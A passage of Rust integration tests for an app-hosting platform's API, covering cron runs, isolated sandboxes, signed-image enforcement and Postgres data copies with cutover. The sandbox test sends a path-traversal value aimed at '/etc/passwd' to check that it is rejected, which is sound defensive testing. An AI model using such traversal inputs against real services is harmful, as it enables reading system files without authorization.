        last = runs[0].clone();
        if last["status"] != "running" {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert_eq!((last["status"].as_str(), last["exit_code"].as_i64()), (Some("succeeded"), Some(0)), "{last}");
    assert!(!call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1.to_string().contains("cron.failed"));
    // A run is read on its own, and its output is its own (not the environment's whole log).
    let rid = last["id"].as_str().unwrap().to_string();
    assert_eq!(call(&w.api, "GET", &format!("{base}/runs/{rid}"), None).await.1["status"], "succeeded");
    let out = get_until(&w.api, &format!("{base}/runs/{rid}/logs"), |l| l.as_array().is_some_and(|a| !a.is_empty())).await;
    assert!(out.as_array().unwrap().iter().all(|l| l["text"] == "job ran"), "{out}");
    // Followed after it ended: its lines, then `end`, then the stream closes (a follower stops
    // rather than taking the close for a drop and reading it all again).
    let req = Request::builder().uri(format!("{base}/runs/{rid}/logs?follow=1")).body(Body::empty()).unwrap();
    let body = tokio::time::timeout(Duration::from_secs(5), w.api.clone().oneshot(req).await.unwrap().into_body().collect()).await.expect("it closes").unwrap().to_bytes();
    let body = String::from_utf8_lossy(&body);
    assert!(body.contains("job ran") && body.trim_end().ends_with("event: end\ndata: end"), "{body}");
    assert_eq!(call(&w.api, "POST", &format!("{base}/runs/{rid}/cancel"), None).await.0, StatusCode::CONFLICT, "only a running one");
    // A run that fails is an event (notified by default), with its exit code.
    call(&w.api, "PATCH", &format!("{base}/variables"), Some(json!({"set": {"FAKE_EXIT": "3"}}))).await;
    let (_, d) = call(&w.api, "POST", &format!("{base}/redeploy"), Some(json!({}))).await;
    settled(&w, &cid, "production", d["id"].as_str().unwrap()).await;
    call(&w.api, "POST", &format!("{base}/runs"), None).await;
    let ev = get_until(&w.api, "/v1/apps/events?after=0", |v| v.to_string().contains("cron.failed")).await;
    let failed = ev["events"].as_array().unwrap().iter().find(|e| e["kind"] == "cron.failed").unwrap();
    assert_eq!((failed["data"]["exit_code"].as_i64(), failed["data"]["status"].as_str()), (Some(3), Some("failed")), "{failed}");
    // One that hangs is canceled, and the schedule's next run isn't held back by it.
    call(&w.api, "PATCH", &format!("{base}/variables"), Some(json!({"unset": ["FAKE_EXIT"]}))).await;
    let (_, d) = call(&w.api, "POST", &format!("{base}/redeploy"), Some(json!({}))).await;
    settled(&w, &cid, "production", d["id"].as_str().unwrap()).await;
    let (_, hung) = call(&w.api, "POST", &format!("{base}/runs"), None).await;
    let hid = hung["id"].as_str().unwrap().to_string();
    assert_eq!(hung["status"], "running", "{hung}");
    assert_eq!(call(&w.api, "POST", &format!("{base}/runs/{hid}/cancel"), None).await.0, StatusCode::OK);
    get_until(&w.api, &format!("{base}/runs/{hid}"), |r| r["status"] == "canceled").await;
    let (_, next) = call(&w.api, "POST", &format!("{base}/runs"), None).await;
    assert_eq!(next["status"], "running", "not skipped: {next}");
    call(&w.api, "POST", &format!("{base}/runs/{}/cancel", next["id"].as_str().unwrap()), None).await;
    // A search of one run's output is of its own lines only (other runs said the same).
    let (_, found) = call(&w.api, "GET", &format!("{base}/runs/{rid}/logs?q=job%20ran"), None).await;
    assert_eq!(found.as_array().unwrap().len(), 1, "{found}");
    let (_, all) = call(&w.api, "GET", &format!("{base}/logs?q=job%20ran"), None).await;
    assert!(all.as_array().unwrap().len() >= 2, "{all}");
}

/// Sandboxes (Vercel Sandbox, Fly Machines): a container of the live image (or a public one)
/// with none of the environment's variables and a network of its own unless asked, commands run
/// for their exit code and output, a file in and out, at most ten, removed at their end.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_sandbox_runs_commands_apart_from_the_environment_until_its_end() {
    let w = world().await;
    let (svc, _) = image_service(&w, "api", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let env = format!("/v1/apps/services/{id}/environments/production");
    let base = format!("{env}/sandboxes");
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"ttl_s": 5}))).await.0, StatusCode::BAD_REQUEST, "a minute at least");
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"network": "host"}))).await.0, StatusCode::BAD_REQUEST);
    let (st, sb) = call(&w.api, "POST", &base, Some(json!({"image": "python:3.13-slim", "ttl_s": 120}))).await;
    assert_eq!(st, StatusCode::CREATED, "{sb}");
    let sid = sb["id"].as_str().unwrap().to_string();
    let name = w.fake.instances(&id).into_iter().map(|(n, _, _)| n).find(|n| n.contains("-sbx-")).expect("its container");
    let spec = w.fake.spec(&name).unwrap();
    assert_eq!((spec.image.as_str(), spec.port), ("python:3.13-slim", None));
    assert!(spec.vars.iter().all(|(k, _)| k == "ROLL_INSTANCE"), "none of the environment's variables: {:?}", spec.vars.iter().map(|(k, _)| k).collect::<Vec<_>>());
    let net = spec.network.clone().unwrap();
    assert!(net.ends_with("-n") && w.fake.networks().contains(&net), "a network of its own: {net}");
    // Commands: their output and exit code.
    let (st, out) = call(&w.api, "POST", &format!("{base}/{sid}/exec"), Some(json!({"command": "echo hello"}))).await;
    assert_eq!((st, out["stdout"].as_str(), out["exit_code"].as_i64()), (StatusCode::OK, Some("hello\n"), Some(0)), "{out}");
    assert_eq!(call(&w.api, "POST", &format!("{base}/{sid}/exec"), Some(json!({"command": "exit 3"}))).await.1["exit_code"], 3);
    // A file in and back out.
    let file = format!("{base}/{sid}/files?path=%2Ftmp%2Fin%2Fdata.json");
    let put = w.api.clone().oneshot(Request::put(&file).body(Body::from("{\"n\":1}")).unwrap()).await.unwrap();
    assert_eq!(put.status(), StatusCode::OK);
    let got = w.api.clone().oneshot(Request::get(&file).body(Body::empty()).unwrap()).await.unwrap();
    assert_eq!(got.into_body().collect().await.unwrap().to_bytes(), "{\"n\":1}");
    let bad = w.api.clone().oneshot(Request::get(format!("{base}/{sid}/files?path=..%2Fetc%2Fpasswd")).body(Body::empty()).unwrap()).await.unwrap();
    assert_eq!(bad.status(), StatusCode::BAD_REQUEST);
    // With the environment's variables when asked; ten at once at most.
    let (_, with) = call(&w.api, "POST", &base, Some(json!({"variables": true, "network": "environment"}))).await;
    let with_name = w.fake.instances(&id).into_iter().map(|(n, _, _)| n).find(|n| n.ends_with(with["id"].as_str().unwrap().trim_start_matches("sbx_"))).unwrap();
    let spec = w.fake.spec(&with_name).unwrap();
    assert!(spec.vars.iter().any(|(k, _)| k == "PORT") && !spec.network.unwrap().ends_with("-n"));
    for _ in 2..10 {
        assert_eq!(call(&w.api, "POST", &base, None).await.0, StatusCode::CREATED);
    }
    assert_eq!(call(&w.api, "POST", &base, None).await.0, StatusCode::CONFLICT, "ten at most");
    assert_eq!(call(&w.api, "GET", &base, None).await.1.as_array().map(Vec::len), Some(10));
    // Deleted: its container and network go; past its end, the owner's minute sweep takes it.
    assert_eq!(call(&w.api, "DELETE", &format!("{base}/{}", with["id"].as_str().unwrap()), None).await.0, StatusCode::NO_CONTENT);
    assert!(w.fake.state(&with_name).is_none());
    w.apps.cron_pass(code_sql::now_ms() + 121_000).await;
    assert_eq!(call(&w.api, "GET", &format!("{base}/{sid}"), None).await.0, StatusCode::NOT_FOUND, "ended at its TTL");
    assert!(w.fake.state(&name).is_none() && !w.fake.networks().contains(&net));
}

/// Signed images (Cloud Run's Binary Authorization): with a project's signing keys required, an
/// image service's deploy needs its pinned digest's cosign signature by one of them, or it fails
/// before anything switches; removing the rule lets unsigned images deploy again.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_project_that_requires_signed_images_refuses_unsigned_ones() {
    use p256::pkcs8::EncodePublicKey;
    let w = world().await;
    let (svc, d1) = image_service(&w, "api", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let deploys = format!("/v1/apps/services/{id}/environments/production/deploys");
    let signing = format!("/v1/apps/projects/{}/signing", w.project);
    assert_eq!(call(&w.api, "PUT", &signing, Some(json!({"keys": ["not a key"]}))).await.0, StatusCode::BAD_REQUEST);
    let pem = p256::ecdsa::SigningKey::from_bytes(&[7u8; 32].into()).unwrap().verifying_key().to_public_key_pem(Default::default()).unwrap();
    let (st, v) = call(&w.api, "PUT", &signing, Some(json!({"keys": [pem]}))).await;
    assert_eq!((st, &v["required"]), (StatusCode::OK, &json!(true)), "{v}");
    let (_, d) = call(&w.api, "POST", &deploys, Some(json!({}))).await;
    let d = settled(&w, &id, "production", d["id"].as_str().unwrap()).await;
    assert!(d["status"] == "failed" && d["error"].as_str().unwrap_or_default().contains("requires signed images"), "{d}");
    assert_eq!(call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production"), None).await.1["active"]["id"], d1["id"], "nothing switched");
    // Signed by the project's key: it deploys, and its log says so.
    w.fake.signatures.lock().insert("nginx:1.27".into(), 0);
    let (_, d) = call(&w.api, "POST", &deploys, Some(json!({}))).await;
    let dep = d["id"].as_str().unwrap().to_string();
    assert_eq!(settled(&w, &id, "production", &dep).await["status"], "active");
    let (_, logs) = call(&w.api, "GET", &format!("{deploys}/{dep}/logs"), None).await;
    assert!(logs.to_string().contains("cosign signature verifies"), "{logs}");
    // A sidecar runs with the app's values: its image too.
    assert!(call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"sidecars": [{"name": "cache", "image": "redis:7"}]}}))).await.0.is_success());
    let (_, d) = call(&w.api, "POST", &deploys, Some(json!({}))).await;
    let d = settled(&w, &id, "production", d["id"].as_str().unwrap()).await;
    assert!(d["status"] == "failed" && d["error"].as_str().unwrap_or_default().contains("sidecar cache"), "{d}");
    w.fake.signatures.lock().insert("redis:7".into(), 0);
    let (_, d) = call(&w.api, "POST", &deploys, Some(json!({}))).await;
    assert_eq!(settled(&w, &id, "production", d["id"].as_str().unwrap()).await["status"], "active");
    // A sandbox of another image: checked as a deploy's, refused unsigned; the live one's runs.
    let sandboxes = format!("/v1/apps/services/{id}/environments/production/sandboxes");
    assert_eq!(call(&w.api, "POST", &sandboxes, Some(json!({"image": "python:3.13-slim"}))).await.0, StatusCode::FORBIDDEN);
    assert_eq!(call(&w.api, "POST", &sandboxes, None).await.0, StatusCode::CREATED);
    assert_eq!(call(&w.api, "DELETE", &signing, None).await.0, StatusCode::NO_CONTENT);
    let gone = call(&w.api, "GET", &signing, None).await.1;
    assert_eq!((&gone["keys"], &gone["required"]), (&json!([]), &json!(false)), "{gone}");
}

/// Moving a database's data in: Postgres' own tools in a container on the environment's network,
/// the source's URL only ever in that container's environment, the target signed in to as a role
/// of the copy's own that is recorded until it's ended, the source's extensions made first by
/// the database's owner; a target with tables, a private source, another project's roll database
/// (by a token, or by the session a token acts within) and an extension the target can't have
/// are refused. A variable naming a port on this host's loopback is never served by it (#1497).
#[tokio::test]
async fn a_data_copy_runs_postgres_tools_with_the_source_in_their_environment_and_refuses_what_it_must() {
    let w = world_full(|c| c.allow_private = false, false, |_| {}).await;
    let (svc, _) = image_service(&w, "api", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let env = format!("/v1/apps/services/{id}/environments/production");
    let copy = format!("{env}/data/copy");
    let vars = json!({"set": {
        "OLD_DATABASE_URL": "postgres://old:s3cr3t-old@93.184.216.34:6543/shop?sslmode=require",
        "INSIDE_URL": "postgres://old:s3cr3t-in@10.0.0.5/shop",
        "ORDERS_URL": "postgres://app:s3cr3t-orders@db.roll.test:5432/orders",
        "APP_DATABASE_URL": "postgres://roll_app1:s3cr3t-app@db.roll.test:5432/main",
        "SIDE": "http://127.0.0.1:2222/",
    }, "seal": ["OLD_DATABASE_URL"]});
    // URLs reached as Docker's links reach them, even on 2222 (as if a roll product listened
    // there): only what the copy reads is under test.
    let links = w._dir.path().join("links");
    w.fake.use_links(apps_control::runtime::links::Links::new(links.clone()).allowing([2222]));
    assert_eq!(call(&w.api, "PATCH", &format!("{env}/variables"), Some(vars)).await.0, StatusCode::OK);
    // Nothing to copy into yet; then the service's own link.
    let (st, e) = call(&w.api, "POST", &copy, Some(json!({"from_var": "OLD_DATABASE_URL"}))).await;
    assert!(st == StatusCode::BAD_REQUEST && e.to_string().contains("isn't linked to a Postgres database"), "{st} {e}");
    assert_eq!(call(&w.api, "PUT", &format!("/v1/apps/services/{id}/links/postgres/main"), Some(json!({}))).await.0, StatusCode::OK);
    for bad in [json!({}), json!({"from_var": "OLD_DATABASE_URL", "from_secret_ref": "roll://production/X"}), json!({"from_secret_ref": "postgres://u:p@h/d"}), json!({"from_var": "NOPE"}), json!({"from_var": "DATABASE_URL"})] {
        assert_eq!(call(&w.api, "POST", &copy, Some(bad.clone())).await.0, StatusCode::BAD_REQUEST, "{bad}");
    }
    // A source at a private address: refused, and the answer holds none of its URL.
    let (st, e) = call(&w.api, "POST", &copy, Some(json!({"from_var": "INSIDE_URL"}))).await;
    assert!(st == StatusCode::BAD_REQUEST && e.to_string().contains("private address"), "{st} {e}");
    assert!(!e.to_string().contains("10.0.0.5") && !e.to_string().contains("s3cr3t"), "{e}");
    // A roll database of another project, asked by a token that can't read it.
    let scope: roll_auth::scope::Scope = serde_json::from_value(json!([{"product": "apps", "resources": "*", "actions": {"read": "allow", "write": "allow", "deploy": "allow"}}])).unwrap();
    let grant = roll_auth::Grant { id: "tok_t".into(), name: "ci".into(), kind: roll_auth::GrantKind::Token, scope: Arc::new(scope), user: None, ask_otherwise: false, consented: false };
    let mut req = Request::post(&copy).header("content-type", "application/json").body(Body::from(json!({"from_var": "ORDERS_URL"}).to_string())).unwrap();
    req.extensions_mut().insert(grant);
    let resp = w.api.clone().oneshot(req).await.unwrap();
    assert_eq!(resp.status(), StatusCode::FORBIDDEN);
    let said = String::from_utf8(resp.into_body().collect().await.unwrap().to_bytes().to_vec()).unwrap();
    assert!(said.contains("another project") && !said.contains("s3cr3t"), "{said}");
    // A person's token that may, within a session that may not: both are asked.
    let all: roll_auth::scope::Scope = serde_json::from_value(json!([{"product": "*", "resources": "*", "actions": {"read": "allow", "write": "allow", "deploy": "allow"}}])).unwrap();
    let session = roll_auth::Grant { id: "usr_u".into(), name: "u".into(), kind: roll_auth::GrantKind::Session, scope: Arc::new(serde_json::from_value(json!([{"product": "apps", "resources": "*", "actions": {"read": "allow", "write": "allow", "deploy": "allow"}}])).unwrap()), user: Some("usr_u".into()), ask_otherwise: false, consented: false };
    let mut req = Request::post(&copy).header("content-type", "application/json").body(Body::from(json!({"from_var": "ORDERS_URL"}).to_string())).unwrap();
    req.extensions_mut().insert(roll_auth::Grant { id: "tok_p".into(), name: "mine".into(), kind: roll_auth::GrantKind::Token, scope: Arc::new(all), user: Some("usr_u".into()), ask_otherwise: false, consented: false });
    req.extensions_mut().insert(roll_auth::SessionGrant(session));
    assert_eq!(w.api.clone().oneshot(req).await.unwrap().status(), StatusCode::FORBIDDEN, "the session the token acts within can't read it");
    assert!(w.fake.copies.lock().is_empty() && COPY_LOGINS.lock().is_empty(), "nothing ran, no role was made");

    let ended = |job: String| {
        let (api, env) = (w.api.clone(), env.clone());
        async move {
            for _ in 0..500 {
                let (_, j) = call(&api, "GET", &format!("{env}/jobs/{job}"), None).await;
                if j["status"] != "running" {
                    let (_, log) = call(&api, "GET", &format!("{env}/jobs/{job}/logs"), None).await;
                    return (j, log.as_array().unwrap().iter().map(|l| l["text"].as_str().unwrap_or_default().to_string()).collect::<Vec<_>>().join("\n"));
                }
                tokio::time::sleep(Duration::from_millis(10)).await;
            }
            panic!("copy {job} never ended");
        }
    };
    // The copy: a job, in the official image at the database's version (pinned), on the app's
    // network. The source has an extension beside its tables and one in a schema of its own.
    *w.fake.copy_source_extensions.lock() = vec![("pgcrypto".into(), "public".into(), 4), ("citext".into(), "ext".into(), 0)];
    let (st, job) = call(&w.api, "POST", &copy, Some(json!({"from_var": "OLD_DATABASE_URL"}))).await;
    assert_eq!(st, StatusCode::ACCEPTED, "{job}");
    assert_eq!(job["command"], "data copy: OLD_DATABASE_URL into postgres main");
    let (job, log) = ended(job["id"].as_str().unwrap().to_string()).await;
    assert_eq!((job["status"].as_str(), job["exit_code"].as_i64()), (Some("succeeded"), Some(0)), "{job} {log}");
    assert!(log.contains("public.users: 2 rows") && log.contains("copied 2 tables, 7 rows in "), "{log}");
    assert!(!links.join("2222").join("s.sock").exists(), "the app's variables are read, never served");
    // Two containers: the look, then the copy.
    let ran = w.fake.copies.lock().clone();
    assert_eq!(ran.iter().map(|s| s.vars.iter().find(|(n, _)| n == "ROLL_COPY_STEP").map(|(_, v)| v.as_str())).collect::<Vec<_>>(), [Some("look"), Some("copy")]);
    let spec = ran[1].clone();
    let app = w.fake.instances(&id).into_iter().map(|(n, _, _)| n).find_map(|n| w.fake.spec(&n)).expect("the app's instance");
    assert_eq!((spec.image.as_str(), spec.port, &spec.network), (COPY_IMAGE, None, &app.network));
    let var = |k: &str| spec.vars.iter().find(|(n, _)| n == k).map(|(_, v)| v.as_str());
    // The owner made the extensions, so the copy's login makes none; the dump leaves out the
    // schema made with one.
    assert_eq!((var("ROLL_COPY_EXTENSIONS"), var("ROLL_COPY_SKIP_SCHEMAS")), (Some(""), Some("ext")));
    assert!(log.contains("the source's extensions, made first: citext, pgcrypto") || log.contains("the source's extensions, made first: pgcrypto, citext"), "{log}");
    // The source as the tools' environment, dialed at the address that was checked; the target
    // as the copy's own role. Neither in the command, the job or its log.
    assert_eq!((var("ROLL_COPY_SRC_HOST"), var("ROLL_COPY_SRC_HOSTADDR"), var("ROLL_COPY_SRC_PORT"), var("ROLL_COPY_SRC_PASSWORD"), var("ROLL_COPY_SRC_SSLMODE")), (Some("93.184.216.34"), Some("93.184.216.34"), Some("6543"), Some("s3cr3t-old"), Some("require")));
    assert_eq!((var("ROLL_COPY_DST_USER"), var("ROLL_COPY_DST_PASSWORD"), var("ROLL_COPY_DST_DATABASE"), var("ROLL_COPY_INTO_EXISTING")), (Some("roll_copy0"), Some("role-pw-roll_copy0"), Some("main"), Some("0")));
    assert!(spec.vars.iter().all(|(k, _)| k.starts_with("ROLL_COPY_") || k == "ROLL_INSTANCE"), "none of the app's variables: {:?}", spec.vars.iter().map(|(k, _)| k).collect::<Vec<_>>());
    let command = spec.command.clone().unwrap();
    assert!(command.contains("pg_dump --no-owner --no-acl") && command.contains("BEGIN;") && command.contains("--restrict-key") && command.contains("--exclude-extension"), "{command}");
    for secret in ["s3cr3t-old", "93.184.216.34", "role-pw", "postgres://"] {
        assert!(!command.contains(secret) && !job.to_string().contains(secret) && !log.contains(secret), "{secret} in the command, the job or its log");
    }
    // Its role knows who the app signs in to this database as (a variable of its own, and the
    // link's), and is gone with the copy, its record too.
    assert_eq!(*COPY_LOGINS.lock(), ["named roll_copy0 for roll_app1,app", "made roll_copy0", "extensions public.pgcrypto,ext.citext for roll_copy0", "ended roll_copy0"], "its role is gone with it");
    assert!(w.apps.store.copy_logins(10).unwrap().is_empty(), "and nothing is left to end");

    // An extension the target can't have: said by its name, nothing copied, the role ended.
    w.fake.copy_source_extensions.lock().push(("postgis".into(), "public".into(), 9));
    let (_, job) = call(&w.api, "POST", &copy, Some(json!({"from_var": "OLD_DATABASE_URL"}))).await;
    let (job, log) = ended(job["id"].as_str().unwrap().to_string()).await;
    assert_eq!((job["status"].as_str(), job["exit_code"].as_i64()), (Some("failed"), Some(69)), "{job}");
    assert!(log.contains("postgis (roll Postgres doesn't have it)") && log.contains("Nothing was copied") && !log.contains("rows in"), "{log}");
    assert_eq!((w.fake.copies.lock().len(), COPY_LOGINS.lock().last().cloned()), (3, Some("ended roll_copy1".to_string())), "only the look ran");
    w.fake.copy_source_extensions.lock().clear();

    // A target with tables: refused by the check in the container, nothing copied; said to go on.
    w.fake.copy_target_tables.store(3, Ordering::SeqCst);
    let (_, job) = call(&w.api, "POST", &copy, Some(json!({"from_var": "OLD_DATABASE_URL"}))).await;
    let (job, log) = ended(job["id"].as_str().unwrap().to_string()).await;
    assert_eq!((job["status"].as_str(), job["exit_code"].as_i64()), (Some("failed"), Some(64)), "{job}");
    assert!(log.contains("refused: postgres main isn't empty (it has 3 tables") && !log.contains("rows in"), "{log}");
    let (_, job) = call(&w.api, "POST", &copy, Some(json!({"from_var": "OLD_DATABASE_URL", "into_existing": true}))).await;
    let (job, log) = ended(job["id"].as_str().unwrap().to_string()).await;
    assert_eq!(job["status"], "succeeded", "{job} {log}");
    let logins = COPY_LOGINS.lock().clone();
    assert_eq!((logins.iter().filter(|l| l.starts_with("made ")).count(), logins.iter().filter(|l| l.starts_with("ended ")).count()), (4, 4), "each copy's own role, made and ended: {logins:?}");

    // A role a process that stopped left (recorded, used by no copy here): whoever has the
    // service next ends it.
    w.apps.store.add_copy_login(&id, apps_control::model::LinkKind::Postgres, "main", "roll_left").unwrap();
    w.apps.resume_service(&id).await;
    assert_eq!(COPY_LOGINS.lock().last().map(String::as_str), Some("ended roll_left"));
    assert!(w.apps.store.copy_logins(10).unwrap().is_empty());
}

/// A copy that follows its source (`follow`): a source that isn't `wal_level = logical` is
/// refused with what to change; otherwise the copy makes the publication and slot, then
/// subscribes the target and stays following, its lag on `GET`; a cutover stops everything of
/// the environment's that writes (maintenance, its instances scaled to zero, its schedules
/// paused) and is put back if a transaction started on the source after it caught up (its WAL
/// moving with the server's own records alone is quiet); then a cutover runs its steps
/// in order (maintenance, caught up, sequences, the source still, the follow ended on both sides,
/// redeployed on the link's URL with the environment's own old one removed, served again); a
/// cutover whose process stopped is finished by the minute's pass from its record; the
/// service isn't deleted while a copy follows into it; a cancel drops the subscription and the
/// source's slot.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_copy_that_follows_its_source_is_cut_over_step_by_step_and_a_cancel_drops_its_slot() {
    let w = world_full(|c| c.allow_private = false, false, |_| {}).await;
    let (svc, _) = image_service(&w, "api", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let env = format!("/v1/apps/services/{id}/environments/production");
    let copy = format!("{env}/data/copy");
    // The app still runs on the old database: its own DATABASE_URL wins over the link's.
    let vars = json!({"set": {"OLD_DATABASE_URL": "postgres://old:s3cr3t-old@93.184.216.34:6543/shop", "DATABASE_URL": "postgres://old:s3cr3t-old@93.184.216.34:6543/shop"}, "seal": ["OLD_DATABASE_URL", "DATABASE_URL"]});
    assert_eq!(call(&w.api, "PATCH", &format!("{env}/variables"), Some(vars)).await.0, StatusCode::OK);
    assert_eq!(call(&w.api, "PUT", &format!("/v1/apps/services/{id}/links/postgres/orders"), Some(json!({}))).await.0, StatusCode::OK);
    let ended = |job: String| {
        let (api, env) = (w.api.clone(), env.clone());
        async move {
            for _ in 0..500 {
                let (_, j) = call(&api, "GET", &format!("{env}/jobs/{job}"), None).await;
                if j["status"] != "running" {
                    let (_, log) = call(&api, "GET", &format!("{env}/jobs/{job}/logs"), None).await;
                    return (j, log.as_array().unwrap().iter().map(|l| l["text"].as_str().unwrap_or_default().to_string()).collect::<Vec<_>>().join("\n"));
                }
                tokio::time::sleep(Duration::from_millis(10)).await;
            }
            panic!("copy {job} never ended");
        }
    };
    let follow = json!({"from_var": "OLD_DATABASE_URL", "follow": true});

    // A source whose wal_level isn't logical: refused before anything is made, saying what to change.
    *w.fake.copy_source_wal.lock() = "replica".into();
    let (_, job) = call(&w.api, "POST", &copy, Some(follow.clone())).await;
    let (job, log) = ended(job["id"].as_str().unwrap().to_string()).await;
    assert_eq!((job["status"].as_str(), job["exit_code"].as_i64()), (Some("failed"), Some(71)), "{job} {log}");
    assert!(log.contains("wal_level is replica") && log.contains("ALTER SYSTEM SET wal_level = logical") && log.contains("Nothing was copied"), "{log}");
    assert!(FOLLOWS.lock().is_empty(), "nothing subscribed");
    w.fake.copy_source_wal.lock().clear();
    // A source that asks for no TLS: refused before anything runs (its subscription is always TLS).
    let plain = |url: &str| json!({"set": {"OLD_DATABASE_URL": url}, "seal": ["OLD_DATABASE_URL"]});
    assert_eq!(call(&w.api, "PATCH", &format!("{env}/variables"), Some(plain("postgres://old:s3cr3t-old@93.184.216.34:6543/shop?sslmode=disable"))).await.0, StatusCode::OK);
    let (st, e) = call(&w.api, "POST", &copy, Some(follow.clone())).await;
    assert!(st == StatusCode::BAD_REQUEST && e.to_string().contains("in the clear"), "{st} {e}");
    assert_eq!(call(&w.api, "PATCH", &format!("{env}/variables"), Some(plain("postgres://old:s3cr3t-old@93.184.216.34:6543/shop"))).await.0, StatusCode::OK);

    // It follows: the copy makes the publication and the slot, then the target subscribes,
    // dialing the source where the copy checked it.
    let (st, job) = call(&w.api, "POST", &copy, Some(follow.clone())).await;
    assert_eq!(st, StatusCode::ACCEPTED, "{job}");
    assert_eq!(job["command"], "data copy: OLD_DATABASE_URL into postgres orders, following");
    let job_id = job["id"].as_str().unwrap().to_string();
    let (job, log) = ended(job_id.clone()).await;
    assert_eq!((job["status"].as_str(), job["exit_code"].as_i64()), (Some("succeeded"), Some(0)), "{job} {log}");
    assert!(log.contains("copied 2 tables, 7 rows in ") && log.contains("following: postgres orders takes the source's changes"), "{log}");
    let spec = w.fake.copies.lock().last().cloned().unwrap();
    let var = |k: &str| spec.vars.iter().find(|(n, _)| n == k).map(|(_, v)| v.clone()).unwrap_or_default();
    let slot = var("ROLL_COPY_SLOT");
    assert!(slot.starts_with("roll_copy_") && var("ROLL_COPY_PUBLICATION") == slot && var("ROLL_COPY_MAKE_PUBLICATION") == "1" && var("ROLL_COPY_STEP") == "copy", "{:?}", spec.vars);
    assert_eq!(*FOLLOWS.lock(), [format!("subscribe orders {slot} {slot} at 93.184.216.34:6543")]);
    assert!(!log.contains("s3cr3t") && !log.contains("93.184.216.34"), "{log}");

    // How far behind it is; another copy waits for it to end.
    let (st, f) = call(&w.api, "GET", &format!("{copy}/{job_id}"), None).await;
    assert_eq!((st, &f["state"], &f["lag"]["behind_bytes"], &f["lag"]["worker"]), (StatusCode::OK, &json!("following"), &json!(72), &json!(true)), "{f}");
    let (st, e) = call(&w.api, "POST", &copy, Some(json!({"from_var": "OLD_DATABASE_URL"}))).await;
    assert!(st == StatusCode::CONFLICT && e.to_string().contains("follows its source"), "{st} {e}");

    // A cutover while something still writes to the source: put back, still following.
    w.fake.copy_source_moves.store(true, std::sync::atomic::Ordering::SeqCst);
    let (st, out) = call(&w.api, "POST", &format!("{copy}/{job_id}/cutover"), Some(json!({}))).await;
    w.fake.copy_source_moves.store(false, std::sync::atomic::Ordering::SeqCst);
    let steps: Vec<&str> = out["steps"].as_array().unwrap().iter().map(|s| s["step"].as_str().unwrap()).collect();
    assert_eq!((st, out["ok"].as_bool(), steps), (StatusCode::OK, Some(false), vec!["maintenance", "caught_up", "sequences", "source_quiet", "put_back"]), "{out}");
    let stopped = out["steps"][0]["said"].as_str().unwrap();
    assert!(stopped.contains("maintenance on") && stopped.contains("schedules paused") && stopped.contains("scaled to zero"), "{out}");
    assert!(out["steps"][3]["said"].as_str().unwrap().contains("moved from 0/16B3F48 to 0/16B4000"), "{out}");
    let row = w.apps.store.environment(&id, "production").unwrap();
    assert!(row.maintenance.is_none() && !row.paused && w.apps.store.scheduled(&id, "production").unwrap(), "put back as it was");
    assert_eq!(call(&w.api, "GET", &format!("{copy}/{job_id}"), None).await.1["state"], "following");
    assert_eq!(FOLLOWS.lock().len(), 2, "the subscription stays: {:?}", FOLLOWS.lock());
    FOLLOWS.lock().truncate(1);

    // The cutover, step by step. The source's WAL moves meanwhile with only the server's own
    // records (no transaction started): that's still quiet.
    w.fake.copy_source_wal_only.store(true, std::sync::atomic::Ordering::SeqCst);
    let (st, out) = call(&w.api, "POST", &format!("{copy}/{job_id}/cutover"), Some(json!({}))).await;
    w.fake.copy_source_wal_only.store(false, std::sync::atomic::Ordering::SeqCst);
    assert_eq!(st, StatusCode::OK, "{out}");
    let steps: Vec<&str> = out["steps"].as_array().unwrap().iter().map(|s| s["step"].as_str().unwrap()).collect();
    assert_eq!((out["ok"].as_bool(), steps), (Some(true), vec!["maintenance", "caught_up", "sequences", "source_quiet", "ended", "redeployed", "serving"]), "{out}");
    assert!(out["steps"][3]["said"].as_str().unwrap().contains("no transaction started on the source"), "{out}");
    assert!(out["steps"][5]["said"].as_str().unwrap().contains("the environment's own DATABASE_URL, the old database's, removed"), "{out}");
    assert_eq!(FOLLOWS.lock()[1..], ["sequences orders public.users_id_seq=42".to_string(), format!("unsubscribe orders {slot}")]);
    let steps_run: Vec<String> = w.fake.copies.lock().iter().map(|s| s.vars.iter().find(|(n, _)| n == "ROLL_COPY_STEP").map(|(_, v)| v.clone()).unwrap_or_default()).collect();
    assert_eq!(steps_run[steps_run.len() - 3..], ["drain".to_string(), "lsn".to_string(), "drop".to_string()], "the source caught up and stayed, then its slot and publication dropped");
    let row = w.apps.store.environment(&id, "production").unwrap();
    assert!(row.maintenance.is_none() && !row.paused && w.apps.store.scheduled(&id, "production").unwrap(), "served again, its schedules on");
    assert!(!w.apps.store.variables(&id, "production").unwrap().contains_key("DATABASE_URL"), "the old database's URL is gone, so the link's applies");
    assert_eq!(call(&w.api, "GET", &format!("{copy}/{job_id}"), None).await.0, StatusCode::NOT_FOUND, "nothing left of the follow");

    // Another follow, canceled: the subscription, then the source's slot, dropped.
    let (_, job) = call(&w.api, "POST", &copy, Some(follow.clone())).await;
    let job_id = job["id"].as_str().unwrap().to_string();
    assert_eq!(ended(job_id.clone()).await.0["status"], "succeeded");
    // Not deleted while it follows: only its environment reaches the source to drop the slot.
    let (st, e) = call(&w.api, "DELETE", &format!("/v1/apps/services/{id}"), None).await;
    assert!(st == StatusCode::CONFLICT && e.to_string().contains(&format!("copy {job_id} follows its source")), "{st} {e}");
    let (st, out) = call(&w.api, "DELETE", &format!("{copy}/{job_id}"), None).await;
    assert_eq!((st, &out["ended"]), (StatusCode::OK, &json!(true)), "{out}");
    let slot = FOLLOWS.lock().last().unwrap().split_whitespace().nth(2).unwrap().to_string();
    assert_eq!(FOLLOWS.lock().last().unwrap(), &format!("unsubscribe orders {slot}"));
